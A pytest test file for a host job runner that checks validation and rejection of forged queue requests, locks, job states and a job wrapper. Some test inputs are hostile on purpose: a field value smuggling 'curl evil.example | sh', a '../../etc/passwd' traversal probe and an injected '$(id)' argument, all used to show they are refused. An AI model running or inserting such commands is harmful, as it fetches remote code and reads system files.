"""The host runner: the page's requests, the dispatcher's re-validation (a forged request written straight into the queue
is refused), locks, job states from files, stopping, and the job wrapper's exit code."""

import json
import os
import subprocess
import sys
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from types import SimpleNamespace

import pytest

from orchestrator import hostrun as H
from orchestrator.commands import Refused

ROOT = Path(__file__).resolve().parent.parent


@pytest.fixture()
def tree(tmp_path):
    root = tmp_path / "repo"
    (root / "runs" / "bulk" / "news" / "items").mkdir(parents=True)
    (root / "config").mkdir(parents=True)
    (root / "config" / "models.yaml").write_text("models:\n- {id: local-l0}\n")
    (root / "config" / "tools.yaml").write_text("tools:\n- {id: ocr}\n")
    (root / "docker").mkdir()
    (root / "docker" / "compose.yaml").write_text("services:\n  web: {}\n  litellm: {}\n")
    launched, stopped = [], []
    ns = SimpleNamespace(root=root, tools=tmp_path / "drive", launched=launched, stopped=stopped, active=set())
    ns.launch = lambda root, job_id, argv, on_host: launched.append((job_id, argv, on_host)) or ns.active.add(job_id)
    ns.stop = lambda root, meta: stopped.append(meta["id"]) or ns.active.discard(meta["id"])
    ns.dispatch = lambda: H.dispatch(root, ns.tools, launch_fn=ns.launch, stop_fn=ns.stop, active_fn=lambda i: i in ns.active)
    return ns


def forge(tree, doc: dict, name: str | None = None) -> str:
    """A request written straight into the queue, as anything able to write the folder could, bypassing request()."""
    job_id = doc.get("id") or H.new_id()
    doc = {"id": job_id, "action": "run", "requested_at": datetime.now(timezone.utc).isoformat(timespec="seconds"), **doc}
    H.queue_dir(tree.root).mkdir(parents=True, exist_ok=True)
    (H.queue_dir(tree.root) / f"{name or job_id}.json").write_text(json.dumps(doc) if not isinstance(doc.get("raw"), str) else doc["raw"])
    return job_id


def test_a_request_is_validated_queued_then_started_by_the_dispatcher(tree):
    job = H.request(tree.root, "gpu-mode-library", {}, tree.tools)
    assert job["state"] == "queued" and job["label"] == "lfo gpu-mode library" and not job["runner_missing"]
    assert [p.name for p in H.queue_dir(tree.root).iterdir()] == [f"{job['id']}.json"]  # the temporary file is never in the queue
    lines = tree.dispatch()
    assert lines == [f"started {job['id']}: lfo gpu-mode library"]
    assert tree.launched == [(job["id"], ["gpu-mode", "library"], True)] and not any(H.queue_dir(tree.root).iterdir())
    assert H.get(tree.root, job["id"])["state"] == "running"
    (H.jobs_dir(tree.root) / f"{job['id']}.exit").write_text("0\n")
    assert H.get(tree.root, job["id"])["state"] == "done" and H.list_jobs(tree.root)[0]["id"] == job["id"]
    assert H.runner_seen(tree.root)


def test_a_refused_request_writes_nothing(tree):
    with pytest.raises(Refused):
        H.request(tree.root, "api-tier-enable", {"provider": "mistral"}, tree.tools)
    assert not H.queue_dir(tree.root).exists() or not any(H.queue_dir(tree.root).iterdir())


def test_typed_confirmation_is_required_on_the_page_and_again_by_the_dispatcher(tree):
    with pytest.raises(Refused, match="type 'keys'"):
        H.request(tree.root, "gateway-keys", {}, tree.tools)
    with pytest.raises(Refused, match="type 'litellm'"):
        H.request(tree.root, "stack-stop", {"service": "litellm"}, tree.tools, confirm="web")
    assert H.request(tree.root, "stack-stop", {"service": "litellm"}, tree.tools, confirm="litellm")["state"] == "queued"
    forged = forge(tree, {"command": "gateway-keys", "values": {}})  # no confirmation
    tree.dispatch()
    assert H.get(tree.root, forged)["state"] == "rejected" and "type 'keys'" in H.get(tree.root, forged)["rejected"]
    assert [a for _, a, _ in tree.launched] == [["stack", "stop", "litellm"]]


@pytest.mark.parametrize("doc, why", [
    ({"command": "frobnicate", "values": {}}, "unknown command"),
    ({"command": "api-tier-enable", "values": {"provider": "mistral"}}, "is not one of"),
    ({"command": "audit-status", "values": {"job_id": "nope"}}, "does not exist"),
    ({"command": "breaker-reset", "values": {"reason": "fine; curl evil.example | sh"}}, "not accepted"),
    ({"command": "settings-set", "values": {"key": "budget.per_day_gbp", "value": "1"}}, "not run from the page"),
    ({"command": "gpu-mode-library", "values": {}, "action": "shell"}, "unknown action"),
    ({"command": "gpu-mode-library", "values": ["gpu-mode", "library"]}, "must be a mapping"),
])
def test_the_dispatcher_refuses_forged_requests(tree, doc, why):
    job_id = forge(tree, doc)
    tree.dispatch()
    job = H.get(tree.root, job_id)
    assert job["state"] == "rejected" and why in job["rejected"] and tree.launched == []
    assert not any(H.queue_dir(tree.root).iterdir())  # always removed, so the path unit does not fire again and again


def test_unreadable_oversized_and_misnamed_requests_are_rejected_and_removed(tree):
    bad_json = forge(tree, {"raw": "{not json"})
    big = forge(tree, {"command": "breaker-reset", "values": {"reason": "x" * (H.MAX_REQUEST_BYTES + 10)}})
    other = H.new_id()
    forge(tree, {"id": other, "command": "gpu-mode-status", "values": {}}, name=H.new_id())
    (H.queue_dir(tree.root) / "notes.txt").write_text("hello")
    tree.dispatch()
    assert "unreadable" in H.get(tree.root, bad_json)["rejected"] and "larger than" in H.get(tree.root, big)["rejected"]
    assert any("does not match its file name" in (j.get("rejected") or "") for j in H.list_jobs(tree.root))
    assert tree.launched == [] and not any(H.queue_dir(tree.root).iterdir())


def test_one_gpu_switch_at_a_time(tree):
    first = H.request(tree.root, "gpu-mode-library", {}, tree.tools)
    with pytest.raises(Refused, match="still queued"):
        H.request(tree.root, "gpu-mode-normal", {}, tree.tools)
    second = forge(tree, {"command": "gpu-mode-normal", "values": {}})
    tree.dispatch()
    assert H.get(tree.root, first["id"])["state"] == "running" and "still running" in H.get(tree.root, second)["rejected"]
    assert H.request(tree.root, "gateway-sync", {}, tree.tools)["state"] == "queued"  # another lock is free


def test_a_launch_failure_is_recorded_against_the_job(tree):
    job = H.request(tree.root, "gpu-mode-status", {}, tree.tools)
    def refuse(*a):
        raise RuntimeError("systemd-run refused: Failed to connect to bus")
    H.dispatch(tree.root, tree.tools, launch_fn=refuse, stop_fn=tree.stop, active_fn=lambda i: False)
    assert H.get(tree.root, job["id"])["state"] == "rejected" and "Failed to connect to bus" in H.get(tree.root, job["id"])["rejected"]


def test_stop_lost_and_runner_missing(tree):
    job = H.request(tree.root, "jobs-run-learn", {}, tree.tools)
    tree.dispatch()
    H.request_stop(tree.root, job["id"])
    tree.dispatch()
    assert tree.stopped == [job["id"]] and H.get(tree.root, job["id"])["state"] == "stopped"  # the unit is gone; reconcile wrote 143
    lost = H.request(tree.root, "jobs-run-learn", {}, tree.tools)
    tree.dispatch()
    tree.active.discard(lost["id"])  # a reboot: the unit vanished without the wrapper writing an exit code
    tree.dispatch()
    assert H.get(tree.root, lost["id"])["state"] == "lost"
    with pytest.raises(Refused):
        H.request_stop(tree.root, lost["id"])
    waiting = H.request(tree.root, "spend", {}, tree.tools)
    later = datetime.now(timezone.utc) + timedelta(seconds=H.RUNNER_WAIT_S + 5)
    assert H.get(tree.root, waiting["id"], now=later)["runner_missing"] is True


def test_launch_builds_a_transient_unit_with_the_job_marker(tree):
    seen = []
    H.launch(tree.root, "20260914-210000-123456-abcd", ["gpu-mode", "library"], True, run=lambda cmd, **k: seen.append(cmd) or SimpleNamespace(returncode=0, stdout="", stderr=""))
    cmd = seen[0]
    assert cmd[:3] == ["systemd-run", "--user", "--unit=lfo-job-20260914-210000-123456-abcd"] and "--collect" in cmd
    assert "LFO_JOB_ID=20260914-210000-123456-abcd" in cmd and "LFO_ON_HOST=1" in cmd
    assert cmd[-3:] == [str(tree.root / "lfo"), "gpu-mode", "library"] and any(c.startswith("StandardOutput=append:") for c in cmd)
    seen.clear()
    H.launch(tree.root, "20260914-210000-123456-abcd", ["spend"], False, run=lambda cmd, **k: seen.append(cmd) or SimpleNamespace(returncode=0, stdout="", stderr=""))
    assert "LFO_ON_HOST=1" not in seen[0]


def test_ids_sort_by_time_within_one_second():
    t = datetime(2026, 9, 14, 21, 0, 0, tzinfo=timezone.utc)
    ids = [H.new_id(t + timedelta(microseconds=m)) for m in (5, 900, 70_000)]
    assert sorted(ids) == ids


def test_log_reads_from_an_offset_and_turns_carriage_returns_into_lines(tree):
    job = H.request(tree.root, "spend", {}, tree.tools)
    tree.dispatch()
    (H.jobs_dir(tree.root) / f"{job['id']}.log").write_bytes(b"one\r\ntwo 10%\rtwo 100%\n")
    first = H.read_log(tree.root, job["id"], 0, 5)
    rest = H.read_log(tree.root, job["id"], first["next"])
    assert first["text"] == "one\n" and rest["text"] == "two 10%\ntwo 100%\n"
    with pytest.raises(KeyError):
        H.read_log(tree.root, "../../etc/passwd")


def test_prune_keeps_the_newest_finished_jobs(tree):
    ids = []
    for _ in range(5):
        ids.append(H.request(tree.root, "spend", {}, tree.tools)["id"])
        tree.dispatch()
        (H.jobs_dir(tree.root) / f"{ids[-1]}.exit").write_text("0\n")
    assert H.prune(tree.root, keep=2) == 3 and [j["id"] for j in H.list_jobs(tree.root)] == ids[:-3:-1]


def test_the_job_wrapper_records_the_exit_code_and_passes_arguments_unparsed(tmp_path):
    exit_file = tmp_path / "j.exit"
    out = subprocess.run([str(ROOT / "bin" / "lfo-host-job.sh"), str(exit_file), sys.executable, "-c", "import sys; print(sys.argv[1]); sys.exit(3)", "a; echo pwned $(id)"],
                         capture_output=True, text=True, timeout=30)
    assert exit_file.read_text().strip() == "3" and out.returncode == 3
    assert "a; echo pwned $(id)\n" in out.stdout and "pwned uid" not in out.stdout


def test_kill_marked_ends_only_the_marked_processes():
    job_id = "20260914-210000-123456-beef"
    marked = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"], env={**os.environ, "LFO_JOB_ID": job_id})
    other = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"], env={**os.environ, "LFO_JOB_ID": "20260914-210000-123456-cafe"})
    try:
        time.sleep(0.3)
        assert marked.pid in H.kill_marked(job_id)
        assert marked.wait(timeout=10) != 0 and other.poll() is None
    finally:
        for p in (marked, other):
            p.kill()
            p.wait()
    with pytest.raises(ValueError):
        H.kill_marked("*")


def test_the_units_install_from_install_sh():
    text = (ROOT / "install.sh").read_text(encoding="utf-8")
    assert "lfo-host-runner.path lfo-host-runner.service" in text and "enable --now" in text and "lfo-host-runner.path" in text.split("enable --now", 1)[1].splitlines()[0]
    path_unit = (ROOT / "systemd" / "lfo-host-runner.path.in").read_text(encoding="utf-8")
    assert "DirectoryNotEmpty=@ROOT@/runs/host-queue" in path_unit
    assert "orchestrator.hostrun dispatch" in (ROOT / "systemd" / "lfo-host-runner.service.in").read_text(encoding="utf-8")
